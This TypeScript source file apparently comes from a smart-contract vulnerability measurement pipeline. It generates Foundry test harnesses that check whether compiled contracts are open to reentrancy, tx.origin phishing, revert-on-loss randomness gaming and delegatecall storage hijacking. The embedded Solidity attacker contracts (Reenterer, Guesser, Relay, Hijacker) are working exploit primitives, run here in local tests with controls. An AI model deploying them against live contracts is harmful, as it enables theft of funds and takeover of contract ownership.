/**
 * Stage 5 CANDIDATE reproduction templates for classes no frozen template covers. MEASUREMENT ONLY: none is registered in registry.ts
 * (frozen, byte-identical to 88031fc), none is evidence, none is promoted by any result. Each reads the compiler ABI and creation
 * bytecode only (the frozen author's inputs); the class label, claims and source text are never read. Each harness deploys the ORIGINAL
 * creation bytecode, uses only the frozen cheatcode allow-list, and is run twice; a result is kept only when both runs agree.
 *
 *   T-REENT@1c   reentrancy         a receiver that re-enters the withdrawal while it is paid
 *   T-TXORIGIN@1c tx.origin auth    the owner is phished: a contract the owner calls invokes the privileged function
 *   T-RAND@1c    bad randomness     revert-on-loss: an attacker contract keeps a bet only when it wins, within one transaction
 *   T-DELEGATE@1c delegatecall      the attacker passes its own contract to a function that delegatecalls it
 *
 * Every candidate tries EVERY function that meets its ABI preconditions (anchors are not chosen from any lead or label), in one forge
 * file per (contract, template); a version's result is the strongest derived outcome over its anchors. Outcomes: supports, weakens,
 * inconclusive (with a code), or abstained (the preconditions do not hold). `supports` additionally needs verified tools.
 */
import { CHEATCODE_ALLOW, FUNDING_WEI } from "./registry.js";
import { cheatcodesUsed, type AbiEntry } from "./template-author.js";
import type { ForgeResult } from "./derive.js";

export const STAGE5_CANDIDATES = {
  "T-REENT@1c": {
    class: "reentrancy", oracle: "O-DRAIN@1c: the re-entering receiver's net gain from one withdrawal exceeds its own credit, and at least one re-entered call succeeded",
    preconditions: "constructor inputs covered by CTOR_POLICY (address = DEPLOYER, integers = 1, bool = true; payable constructors retried with 1 ether); a payable credit function whose inputs are covered (address = the depositor, integers = 0, bool = true); an anchor (any other non-view function) whose inputs are covered (integers = the credit, 1 ether; address = the caller; bool = true)",
    vulnerable: "the re-entering receiver is paid more than its 1 ether credit (the honest account's 10 ether is drained)",
    fixed: "the inner call fails or pays nothing: the receiver is paid its credit only (weakens), or the whole withdrawal reverts while a plain receiver's succeeds (weakens)",
    controls: "C-HONEST: a plain receiver with the same credit is paid by the anchor (else attack_not_executed) and is not paid more than its credit (else oracle_fires_in_control)",
  },
  "T-TXORIGIN@1c": {
    class: "access-control", oracle: "O-PHISH@1c: a call relayed by a contract while the deployer is tx.origin succeeds, where the attacker's own direct call reverts",
    preconditions: "constructor inputs covered by CTOR_POLICY; an anchor (non-view) whose inputs are covered (address = the attacker, integers = 1, bool = true)",
    vulnerable: "the relayed call succeeds with tx.origin = deployer (the attacker's contract acts with the owner's authority)",
    fixed: "the relayed call reverts (msg.sender is checked): weakens",
    controls: "C-PRIV: the attacker's direct call reverts and the deployer's direct call succeeds (else not privileged / attack_not_executed); C-NOOP: the same relay with tx.origin = honest reverts (else oracle_fires_in_control)",
  },
  "T-RAND@1c": {
    class: "bad-randomness", oracle: "O-RAND@1c: an attacker contract that reverts every losing bet ends with more ether than it started with",
    preconditions: "constructor inputs covered by CTOR_POLICY, payable or not (deployed with 0, else with 1 ether as the initial pot); a payable anchor with no input or exactly one input of type uintN, intN or bool; bets of 1, 0.1 or 0.01 ether; guesses 0..255 (or false, true); 8 fixed block contexts (vm.roll, vm.warp, vm.prevrandao: an attacker chooses the block it plays in)",
    vulnerable: "some guess and bet win within the transaction: the attacker keeps only winning bets and gains",
    fixed: "no bet is settled in the same transaction (commit-reveal or a future block): no gain (weakens)",
    controls: "a bet is accepted by a plain call (else attack_not_executed); a plain bet with a constant guess does not win in every block context (else oracle_fires_in_control: the game pays everyone)",
  },
  "T-DELEGATE@1c": {
    class: "access-control", oracle: "O-HIJACK@1c: after the attacker's call, a storage word in slots 0..15 equals the attacker's address that did not before",
    preconditions: "constructor inputs covered by CTOR_POLICY; a non-view anchor whose inputs are one address and optionally one bytes (any order)",
    vulnerable: "the target delegatecalls the attacker's contract, which writes the attacker into the target's storage",
    fixed: "the call reverts or does not delegatecall the given address: weakens",
    controls: "C-NOOP: no storage word equals the attacker before the call (else oracle_fires_in_control)",
  },
} as const;
export type CandidateId = keyof typeof STAGE5_CANDIDATES;

export type Anchor = { anchor: string; credit?: string; key: string };
export type AuthoredS5 = { ok: true; content: string; anchors: Anchor[]; observations: string[]; capped: number } | { ok: false; code: "abstained"; reason: string };
export type DerivedS5 = { key: string; anchor: string; credit?: string; outcome: "supports" | "weakens" | "inconclusive"; code: string; observations: Record<string, boolean | null> };

export const MAX_ANCHORS = 12;
/** every candidate: the frozen allow-list plus roll and warp, used only to start at a realistic block (no ffi, file system, environment or
 * fork). Stage 5 development finding: at forge's default timestamp 1 every time-locked withdrawal reverts (EtherStore). */
export const REALISTIC_BLOCK = { number: 18_000_000, timestamp: 1_700_000_000 } as const;
export const STAGE5_CHEATCODES_ALL = [...CHEATCODE_ALLOW, "roll", "warp"] as const;
/** T-RAND@1c also sets prevrandao (8 fixed block contexts: an attacker chooses the block it plays in) */
export const STAGE5_CHEATCODES = [...STAGE5_CHEATCODES_ALL, "prevrandao"] as const;
export const BLOCK_CONTEXTS = 8;
const isPayable = (e: AbiEntry) => e.stateMutability === "payable" || e.payable === true;
const isView = (e: AbiEntry) => e.stateMutability === "view" || e.stateMutability === "pure" || e.constant === true;
const SAFE = /^[A-Za-z_][A-Za-z0-9_]{0,100}$/;
const sig = (e: AbiEntry) => `${e.name}(${(e.inputs ?? []).map((i) => i.type).join(",")})`;
const sel = (e: AbiEntry) => `bytes4(keccak256("${sig(e)}"))`;
/** an argument policy: Solidity expression for a type given the caller `who`, or null when the type is not covered */
type Policy = (type: string) => string | null;
const intOf = (t: string) => /^(u?int)(\d{0,3})$/.exec(t);
const policy = (uint: string, addr: string): Policy => (t) => {
  if (t === "address") return addr;
  if (t === "bool") return "true";
  const u = intOf(t); if (u) return `${u[1]}${u[2] || "256"}(${uint})`;
  return null;
};
const encode = (e: AbiEntry, p: Policy): string | null => {
  const args: string[] = []; for (const i of e.inputs ?? []) { const a = p(i.type); if (a === null) return null; args.push(a); }
  return `abi.encodeWithSelector(${sel(e)}${args.length ? `, ${args.join(", ")}` : ""})`;
};
const functions = (abi: readonly AbiEntry[]) => abi.filter((e) => e.type === "function" && e.name && SAFE.test(e.name));
/** constructor arguments by a fixed policy (Stage 5 development finding: most abstentions were constructors with inputs): address =
 * DEPLOYER, integers = 1, bool = true; any other type is not covered and the contract is abstained on */
export const CTOR_POLICY = policy("1", "DEPLOYER");
export const ctorArgs = (abi: readonly AbiEntry[]): string | null => {
  const c = abi.find((e) => e.type === "constructor"); if (!c || !(c.inputs ?? []).length) return "";
  const a: string[] = []; for (const i of c.inputs ?? []) { const x = CTOR_POLICY(i.type); if (x === null) return null; a.push(x); }
  return `abi.encode(${a.join(", ")})`;
};
const ctorOk = (abi: readonly AbiEntry[]) => ctorArgs(abi) !== null;
const ctorPayable = (abi: readonly AbiEntry[]) => { const c = abi.find((e) => e.type === "constructor"); return !!c && isPayable(c); };

const HEAD = (id: string, file: string, contract: string, compiler: string) => `// SPDX-License-Identifier: UNLICENSED
// CANDIDATE ${id} (Stage 5, MEASUREMENT ONLY, not registered, never evidence). Target: ${file}:${contract}, ORIGINAL creation bytecode (${compiler}).
pragma solidity 0.8.28;
import {Test} from "forge-std/Test.sol";

contract Plain {
    receive() external payable {}
    function act(address t, bytes calldata d, uint256 v) external returns (bool ok) { (ok, ) = t.call{value: v}(d); }
}
contract Reenterer {
    address internal target; bytes internal again; uint256 internal depth; uint256 public reentered;
    receive() external payable {
        if (depth < 4 && target != address(0)) { depth++; (bool ok, ) = target.call(again); if (ok) reentered++; }
    }
    function arm(address t, bytes calldata d) external { target = t; again = d; depth = 0; reentered = 0; }
    function act(address t, bytes calldata d, uint256 v) external returns (bool ok) { (ok, ) = t.call{value: v}(d); }
}
contract Relay {
    function relay(address t, bytes calldata d) external returns (bool ok) { (ok, ) = t.call(d); }
}
contract Guesser {
    receive() external payable {}
    function bet(address t, bytes calldata d, uint256 v) external {
        uint256 b = address(this).balance;
        (bool ok, ) = t.call{value: v}(d);
        require(ok && address(this).balance > b, "lost");
    }
    /** revert-on-loss: each try is a sub-call that reverts unless it gained */
    function play(address t, bytes[] calldata ds, uint256[] calldata vs) external returns (bool won) {
        for (uint256 j = 0; j < vs.length && !won; j++) for (uint256 i = 0; i < ds.length && !won; i++) {
            try this.bet(t, ds[i], vs[j]) { won = true; } catch {}
        }
    }
}
contract Hijacker {
    fallback() external payable { address a = address(uint160(0xA77AC)); assembly { for { let i := 0 } lt(i, 16) { i := add(i, 1) } { sstore(i, a) } } }
}
`;
const BASE = (bytecode: string, payableCtor: boolean, args = "") => `    bytes internal constant CODE = hex"${bytecode}";
    address internal constant DEPLOYER = address(uint160(0xD0D0));
    address internal constant ATTACKER = address(uint160(0xA77AC));
    address internal constant HONEST = address(uint160(0x4011E5));
    function _fund() internal { vm.roll(${REALISTIC_BLOCK.number}); vm.warp(${REALISTIC_BLOCK.timestamp}); vm.deal(DEPLOYER, ${FUNDING_WEI}); vm.deal(ATTACKER, ${FUNDING_WEI}); vm.deal(HONEST, ${FUNDING_WEI}); }
    function _create(uint256 v) internal returns (address t) { bytes memory c = ${args ? `abi.encodePacked(CODE, ${args})` : "CODE"}; vm.prank(DEPLOYER); assembly { t := create(v, add(c, 0x20), mload(c)) } if (t.code.length == 0) t = address(0); }
    function _deploy() internal returns (address t) { t = _create(0);${payableCtor ? " if (t == address(0)) t = _create(1 ether);" : ""} }
    function _call(address from, address t, bytes memory d, uint256 v) internal returns (bool ok) { if (from.balance < v) return false; vm.prank(from); (ok, ) = t.call{value: v}(d); }
    function _try(address from, address t, bytes memory d, uint256 v) internal returns (bool ok) { uint256 s = vm.snapshotState(); ok = _call(from, t, d, v); vm.revertToState(s); }
`;
const tests = (keys: readonly string[], obs: readonly string[]) => keys.flatMap((k) => obs.map((o) => `    function test_${k}_${o}_yes() public { assertTrue(_o_${k}().${o}); }
    function test_${k}_${o}_no() public { assertFalse(_o_${k}().${o}); }`)).join("\n");
const struct = (obs: readonly string[]) => `    struct Obs { ${obs.map((o) => `bool ${o};`).join(" ")} }\n`;

export function authorStage5(id: CandidateId, input: { file: string; contract: string; abi: AbiEntry[]; bytecode: string; compiler: string }): AuthoredS5 {
  if (!/^[0-9a-f]+$/.test(input.bytecode) || input.bytecode.length < 2) return { ok: false, code: "abstained", reason: "no creation bytecode (abstract contract, interface or library)" };
  if (!ctorOk(input.abi)) return { ok: false, code: "abstained", reason: "the constructor takes a parameter type outside the policy (address, integer, bool)" };
  const fns = functions(input.abi); const name = `S5_${id.replace(/[^A-Za-z0-9]/g, "_")}`;
  const count = new Map<string, number>(); for (const f of fns) count.set(f.name!, (count.get(f.name!) ?? 0) + 1);
  const single = (f: AbiEntry) => count.get(f.name!) === 1;
  let anchors: Anchor[] = []; let obs: string[] = []; let body = ""; let total = 0;
  if (id === "T-REENT@1c") {
    const credit = fns.filter((f) => isPayable(f) && single(f) && encode(f, policy("0", "who")) !== null);
    const outs = fns.filter((f) => !isView(f) && single(f) && !credit.includes(f) && encode(f, policy("1 ether", "who")) !== null);
    if (!credit.length) return { ok: false, code: "abstained", reason: "no payable function with covered inputs to create a credit" };
    if (!outs.length) return { ok: false, code: "abstained", reason: "no non-view function with covered inputs to withdraw with" };
    const combos = outs.flatMap((a) => credit.map((c) => ({ a, c }))); total = combos.length;
    obs = ["deployed", "credited", "plainPaid", "plainExcess", "mech", "reentered", "drained"];
    const parts = combos.slice(0, MAX_ANCHORS).map(({ a, c }, k) => {
      anchors.push({ anchor: sig(a), credit: sig(c), key: `k${k}` });
      return `    function _cr${k}(address who) internal pure returns (bytes memory) { who; return ${encode(c, policy("0", "who"))}; }
    function _an${k}(address who) internal pure returns (bytes memory) { who; return ${encode(a, policy("1 ether", "who"))}; }
    function _o_k${k}() internal returns (Obs memory o) {
        _fund();
        address t = _deploy(); if (t == address(0)) return o; o.deployed = true;
        _call(HONEST, t, _cr${k}(HONEST), 10 ether);
        uint256 s = vm.snapshotState();
        { Plain p = new Plain(); vm.deal(address(p), 5 ether); if (p.act(t, _cr${k}(address(p)), 1 ether)) { uint256 b = address(p).balance; p.act(t, _an${k}(address(p)), 0); o.plainPaid = address(p).balance > b; o.plainExcess = address(p).balance > b + 1 ether; } }  // C-HONEST
        vm.revertToState(s);
        Reenterer r = new Reenterer(); vm.deal(address(r), 5 ether);
        o.credited = r.act(t, _cr${k}(address(r)), 1 ether);
        r.arm(t, _an${k}(address(r)));
        uint256 b0 = address(r).balance;
        o.mech = r.act(t, _an${k}(address(r)), 0);
        o.reentered = r.reentered() > 0;
        o.drained = o.mech && address(r).balance > b0 + 1 ether;
    }`;
    });
    body = parts.join("\n");
  } else if (id === "T-TXORIGIN@1c") {
    const outs = fns.filter((f) => !isView(f) && single(f) && encode(f, policy("1", "ATTACKER")) !== null);
    if (!outs.length) return { ok: false, code: "abstained", reason: "no non-view function with covered inputs" };
    obs = ["deployed", "directRevert", "deployerOk", "phishOk", "honestPhishOk"]; total = outs.length;
    body = outs.slice(0, MAX_ANCHORS).map((a, k) => {
      anchors.push({ anchor: sig(a), key: `k${k}` });
      return `    function _an${k}() internal pure returns (bytes memory) { return ${encode(a, policy("1", "ATTACKER"))}; }
    function _o_k${k}() internal returns (Obs memory o) {
        _fund();
        address t = _deploy(); if (t == address(0)) return o; o.deployed = true;
        Relay rl = new Relay();
        o.directRevert = !_try(ATTACKER, t, _an${k}(), 0);                                    // C-PRIV
        o.deployerOk = _try(DEPLOYER, t, _an${k}(), 0);                                       // C-PRIV
        { uint256 s = vm.snapshotState(); vm.prank(HONEST, HONEST); o.honestPhishOk = rl.relay(t, _an${k}()); vm.revertToState(s); }  // C-NOOP
        vm.prank(DEPLOYER, DEPLOYER); o.phishOk = rl.relay(t, _an${k}());
    }`;
    }).join("\n");
  } else if (id === "T-RAND@1c") {
    const outs = fns.filter((f) => isPayable(f) && single(f) && ((f.inputs ?? []).length === 0 || ((f.inputs ?? []).length === 1 && (f.inputs![0]!.type === "bool" || !!intOf(f.inputs![0]!.type)))));
    if (!outs.length) return { ok: false, code: "abstained", reason: "no payable function with no input or one integer or bool input (a bet)" };
    obs = ["deployed", "accepted", "won", "allWin"]; total = outs.length;
    body = outs.slice(0, MAX_ANCHORS).map((a, k) => {
      anchors.push({ anchor: sig(a), key: `k${k}` });
      const t0 = (a.inputs ?? [])[0]?.type; const u = t0 ? intOf(t0) : null;
      const guess = !t0 ? "abi.encodeWithSelector(SEL)" : t0 === "bool" ? "abi.encodeWithSelector(SEL, g % 2 == 1)" : `abi.encodeWithSelector(SEL, ${u![1]}${u![2] || "256"}(${u![1] === "int" ? "int256(g)" : "g"}))`;
      const n = !t0 ? 1 : t0 === "bool" ? 2 : 256;
      return `    function _bets${k}() internal pure returns (bytes[] memory ds) { bytes4 SEL = ${sel(a)}; ds = new bytes[](${n}); for (uint256 g = 0; g < ${n}; g++) ds[g] = ${guess}; }
    function _o_k${k}() internal returns (Obs memory o) {
        _fund();
        address t = _deploy(); if (t == address(0)) return o; o.deployed = true;
        uint256[] memory vs = new uint256[](3); vs[0] = 1 ether; vs[1] = 0.1 ether; vs[2] = 0.01 ether;
        bytes[] memory ds = _bets${k}();
        uint256 v0 = 0; for (uint256 j = 0; j < 3 && !o.accepted; j++) { o.accepted = _try(HONEST, t, ds[0], vs[j]); if (o.accepted) v0 = vs[j]; }
        for (uint256 j = 0; j < 3; j++) _call(HONEST, t, ds[ds.length - 1], vs[j]);            // honest bets add to the pot
        uint256 constantWins = 0;
        for (uint256 c = 0; c < ${BLOCK_CONTEXTS} && !o.won; c++) {
            vm.roll(block.number + 7); vm.warp(block.timestamp + 13); vm.prevrandao(keccak256(abi.encode(c)));
            { uint256 s = vm.snapshotState(); Plain p = new Plain(); vm.deal(address(p), 5 ether); uint256 pb = address(p).balance; if (v0 > 0 && p.act(t, ds[0], v0) && address(p).balance > pb) constantWins++; vm.revertToState(s); }
            Guesser x = new Guesser(); vm.deal(address(x), 5 ether); uint256 b0 = address(x).balance;
            o.won = x.play(t, ds, vs) && address(x).balance > b0;
        }
        o.allWin = !o.won ? false : constantWins == ${BLOCK_CONTEXTS};
    }`;
    }).join("\n");
  } else {
    const outs = fns.filter((f) => { if (isView(f) || !single(f)) return false; const ts = (f.inputs ?? []).map((i) => i.type).sort().join(","); return ts === "address" || ts === "address,bytes"; });
    if (!outs.length) return { ok: false, code: "abstained", reason: "no non-view function taking one address (and optionally bytes)" };
    obs = ["deployed", "preHas", "mech", "hijacked"]; total = outs.length;
    body = outs.slice(0, MAX_ANCHORS).map((a, k) => {
      anchors.push({ anchor: sig(a), key: `k${k}` });
      const args = (a.inputs ?? []).map((i) => (i.type === "address" ? "address(h)" : `abi.encodeWithSignature("x()")`)).join(", ");
      return `    function _o_k${k}() internal returns (Obs memory o) {
        _fund();
        address t = _deploy(); if (t == address(0)) return o; o.deployed = true;
        Hijacker h = new Hijacker();
        for (uint256 i = 0; i < 16; i++) if (vm.load(t, bytes32(i)) == bytes32(uint256(uint160(ATTACKER)))) o.preHas = true;   // C-NOOP
        o.mech = _call(ATTACKER, t, abi.encodeWithSelector(${sel(a)}, ${args}), 0);
        for (uint256 i = 0; i < 16; i++) if (vm.load(t, bytes32(i)) == bytes32(uint256(uint160(ATTACKER)))) o.hijacked = true;
        o.hijacked = o.hijacked && !o.preHas;
    }`;
    }).join("\n");
  }
  const content = `${HEAD(id, input.file, input.contract, input.compiler)}
contract ${name} is Test {
${BASE(input.bytecode, ctorPayable(input.abi), ctorArgs(input.abi) ?? "")}${struct(obs)}${body}
${tests(anchors.map((a) => a.key), obs)}
}
`;
  const allow: readonly string[] = id === "T-RAND@1c" ? STAGE5_CHEATCODES : STAGE5_CHEATCODES_ALL;
  const bad = cheatcodesUsed(content).filter((c) => !allow.includes(c)); if (bad.length) return { ok: false, code: "abstained", reason: `cheatcodes outside the allow-list (${allow.join(",")}): ${bad.join(", ")}` };
  return { ok: true, content, anchors, observations: obs, capped: Math.max(0, total - anchors.length) };
}

/** obs per anchor key: true when only _yes passed, false when only _no passed, null otherwise (as the frozen observe()) */
export function observeS5(results: readonly ForgeResult[], key: string, names: readonly string[]): Record<string, boolean | null> {
  const passed = (n: string) => results.find((r) => r.test.endsWith(`::${n}()`))?.passed;
  return Object.fromEntries(names.map((o) => { const y = passed(`test_${key}_${o}_yes`); const n = passed(`test_${key}_${o}_no`); return [o, y === true && n === false ? true : y === false && n === true ? false : null]; }));
}

export function deriveS5(id: CandidateId, a: Anchor, run1: readonly ForgeResult[], run2: readonly ForgeResult[], names: readonly string[], toolsVerified: boolean): DerivedS5 {
  const o = observeS5(run1, a.key, names); const o2 = observeS5(run2, a.key, names);
  const r = (outcome: DerivedS5["outcome"], code: string): DerivedS5 => ({ key: a.key, anchor: a.anchor, ...(a.credit ? { credit: a.credit } : {}), outcome: outcome === "supports" && !toolsVerified ? "inconclusive" : outcome, code: outcome === "supports" && !toolsVerified ? "tool_unverified" : code, observations: o });
  if (JSON.stringify(o) !== JSON.stringify(o2)) return r("inconclusive", "non_deterministic");
  if (o["deployed"] !== true || names.some((n) => o[n] === null)) return r("inconclusive", "harness_failed");
  if (id === "T-REENT@1c") {
    if (!o["credited"] || !o["plainPaid"]) return r("inconclusive", "attack_not_executed");
    if (o["plainExcess"]) return r("inconclusive", "oracle_fires_in_control");
    if (!o["mech"]) return r("weakens", "mechanism_rejected_by_contract");
    if (o["drained"] && o["reentered"]) return r("supports", "oracle_fired");
    return r("weakens", "consequence_not_demonstrated");
  }
  if (id === "T-TXORIGIN@1c") {
    if (!o["directRevert"]) return r("inconclusive", "not_privileged");
    if (!o["deployerOk"]) return r("inconclusive", "attack_not_executed");
    if (o["honestPhishOk"]) return r("inconclusive", "oracle_fires_in_control");
    return o["phishOk"] ? r("supports", "oracle_fired") : r("weakens", "mechanism_rejected_by_contract");
  }
  if (id === "T-RAND@1c") {
    if (!o["accepted"]) return r("inconclusive", "attack_not_executed");
    if (o["allWin"]) return r("inconclusive", "oracle_fires_in_control");
    return o["won"] ? r("supports", "oracle_fired") : r("weakens", "consequence_not_demonstrated");
  }
  if (o["preHas"]) return r("inconclusive", "oracle_fires_in_control");
  if (!o["mech"]) return r("weakens", "mechanism_rejected_by_contract");
  return o["hijacked"] ? r("supports", "oracle_fired") : r("weakens", "consequence_not_demonstrated");
}

/** the version's result for one template: the strongest outcome over its anchors (supports > weakens > inconclusive) */
export function versionOutcome(ds: readonly DerivedS5[]): { outcome: "supports" | "weakens" | "inconclusive"; code: string; anchors: string[] } {
  for (const o of ["supports", "weakens", "inconclusive"] as const) { const m = ds.filter((d) => d.outcome === o); if (m.length) return { outcome: o, code: [...new Set(m.map((d) => d.code))].sort().join("|"), anchors: m.map((d) => d.anchor) }; }
  return { outcome: "inconclusive", code: "no_anchor", anchors: [] };
}
